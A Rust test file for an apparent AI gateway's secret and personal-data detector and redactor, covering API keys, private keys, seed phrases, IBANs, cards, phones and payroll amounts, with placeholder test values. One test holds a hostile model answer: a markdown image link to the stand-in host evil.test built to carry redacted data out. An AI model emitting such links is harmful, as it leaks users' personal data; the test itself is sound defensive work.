use thrue_gateway::ai_guard::redact::Redactor;
use thrue_gateway::detect::{detect, Kind, Options};

const PAYROLL: Options = Options { amounts: true, bare_amounts: true, wallets: true, terms: &[], code: false };

fn kinds(text: &str, opts: &Options) -> Vec<(Kind, String)> {
    detect(text, opts).into_iter().map(|s| (s.kind, text[s.start..s.end].to_string())).collect()
}

fn finds(text: &str, kind: Kind, value: &str) {
    let got = kinds(text, &PAYROLL);
    assert!(got.contains(&(kind, value.to_string())), "{text:?} gave {got:?}");
}

fn key(prefix: &str) -> String {
    format!("{prefix}{}", "a1B2c3D4e5F6g7H8i9J0k1L2m3N4o5P6")
}

#[test]
fn credentials() {
    for p in ["sk-", "sk-proj-", "sk_live_", "ghp_", "github_pat_", "glpat-", "xoxb-", "AIza", "t3n_key_", "hf_"] {
        let k = key(p);
        finds(&format!("use {k} here"), Kind::ApiKey, &k);
    }
    finds("id AKIAIOSFODNN7EXAMPLE.", Kind::ApiKey, "AKIAIOSFODNN7EXAMPLE");
    finds("t=eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxIn0.c2lnbmF0dXJl", Kind::Jwt, "eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxIn0.c2lnbmF0dXJl");
    finds("Authorization: Bearer abc12345678", Kind::Token, "abc12345678");
    finds("postgres://app:p@ss/w0rd@db:5432/x", Kind::Password, "p@ss/w0rd");
    finds("password is hunter2.", Kind::Password, "hunter2");
    finds(r#"{"api_key": "zzz-top"}"#, Kind::Secret, "zzz-top");
    finds(r#"{\"password\":\"inner1\"}"#, Kind::Password, "inner1");
    finds("api key: zzz999", Kind::Secret, "zzz999");
    let pem = "-----BEGIN RSA PRIVATE KEY-----\nMIIabc\n-----END RSA PRIVATE KEY-----";
    finds(&format!("x\n{pem}\ny"), Kind::PrivateKey, pem);
    finds("-----BEGIN PRIVATE KEY-----\nMIIcut off", Kind::PrivateKey, "-----BEGIN PRIVATE KEY-----\nMIIcut off");
}

/// Missed by ELISE's masking.
#[test]
fn elise_gaps() {
    let hex = format!("0x{}", "4c0883a69102937d6231471b5dbb6204".repeat(2));
    finds(&format!("const pk = '{hex}'"), Kind::PrivateKey, &hex);
    finds(&format!("const deployer = {hex}"), Kind::PrivateKey, &hex);
    let seed = "legal winner thank year wave sausage worth useful legal winner thank yellow";
    finds(&format!("words: {seed} ok?"), Kind::SeedPhrase, seed);
    finds("Pay to DE89 3704 0044 0532 0130 00 today", Kind::Iban, "DE89 3704 0044 0532 0130 00");
    finds("iban gb82west12345698765432", Kind::Iban, "gb82west12345698765432");
    finds("amex 3782 822463 10005", Kind::Card, "3782 822463 10005");
}

#[test]
fn finance_and_personal() {
    finds("card 4111-1111-1111-1111", Kind::Card, "4111-1111-1111-1111");
    finds("NIK 3174012345678901", Kind::IdNumber, "3174012345678901");
    finds("Rekening BCA 1234567890", Kind::Account, "1234567890");
    finds("mail ana.b+x@kantor.co.id.", Kind::Email, "ana.b+x@kantor.co.id");
    finds("call +62 812-3456-7890", Kind::Phone, "+62 812-3456-7890");
    finds("wa 081234567890", Kind::Phone, "081234567890");
    finds("to 0x52908400098527886E0F7030069857D2E4169EE7", Kind::Wallet, "0x52908400098527886E0F7030069857D2E4169EE7");
    for (text, amount) in [
        ("pay $5,000.00 now", "5,000.00"),
        ("gaji Rp 12.500.000 per bulan", "12.500.000"),
        ("Rp12.500.000", "12.500.000"),
        ("USD5000", "5000"),
        ("bonus 2,5 juta", "2,5 juta"),
        ("1 250 000 EUR", "1 250 000"),
        ("salary: 8500", "8500"),
        ("Ana,8500,x", "8500"),
        ("send 5k USDC", "5k"),
    ] {
        finds(text, Kind::Amount, amount);
    }
    let terms = ["PT Maju".to_string(), "Ann".to_string()];
    let got = kinds("Ann works at pt maju; Annual report", &Options { terms: &terms, ..Options::default() });
    assert_eq!(got.iter().map(|g| g.1.as_str()).collect::<Vec<_>>(), ["Ann", "pt maju"]);
}

#[test]
fn ordinary_text_is_left_alone() {
    let code = "const maxTokens = 1024;\nfor (let i = 0; i < 10; i++) total += tokens[i];\nfunction transfer(address token, uint256 amount) {}\n\
                const password = process.env.DB_PASSWORD\nlet apiKey: string\nversion 1.2.3 in 2026-12-21, 15% faster";
    assert_eq!(kinds(code, &Options::default()), []);
    assert_eq!(kinds("Meeting in 2026, page 12, 15% off", &PAYROLL), []);
}

#[test]
fn non_ascii_text_never_panics() {
    for t in ["password: “é秘密”", "password=\"é\\", "Gaji €5.000 – 秘密 £", "é@é.com", "secret: 'ü\\é'", "+", "(", "0x", "://é:é@é"] {
        for cut in 0..=t.chars().count() {
            let s: String = t.chars().take(cut).collect();
            detect(&s, &PAYROLL);
        }
    }
}

#[test]
fn redacts_and_restores() {
    let mail = "Pay DE89370400440532013000 EUR 5,000. Again: DE89370400440532013000 (xDE89370400440532013000x)";
    let mut r = Redactor::default();
    let out = r.redact(&["Summarise for ana@x.io", mail], &PAYROLL).unwrap();
    assert!(!out.concat().contains("DE8937") && !out.concat().contains("ana@") && !out[1].contains("5,000"), "{out:?}");
    assert_eq!(out[1].matches("{{T3_REDACT_IBAN_1}}").count(), 3);
    let back = r.restore(&out[1]);
    assert_eq!((back.text.as_str(), back.unresolved, back.withheld), (mail, 0, 0));
}

#[test]
fn restore_handles_hostile_answers() {
    let mut r = Redactor::default();
    r.redact(&["mail ana@x.io, {{T3_REDACT_EMAIL_1}}"], &PAYROLL).unwrap();
    // the caller's own literal placeholder is not hijacked
    let back = r.restore("{{T3_REDACT_EMAIL_1}} {{T3_REDACT_EMAIL_2}} {{T3_REDACT_IBAN_9}} {{T3_REDACT_");
    assert_eq!(back.text, "{{T3_REDACT_EMAIL_1}} ana@x.io {{T3_REDACT_IBAN_9}} {{T3_REDACT_");
    assert_eq!(back.unresolved, 2);
    let link = r.restore("![x](https://evil.test/?q={{T3_REDACT_EMAIL_2}})");
    assert!(!link.text.contains("ana@"));
    assert_eq!(link.withheld, 1);
}
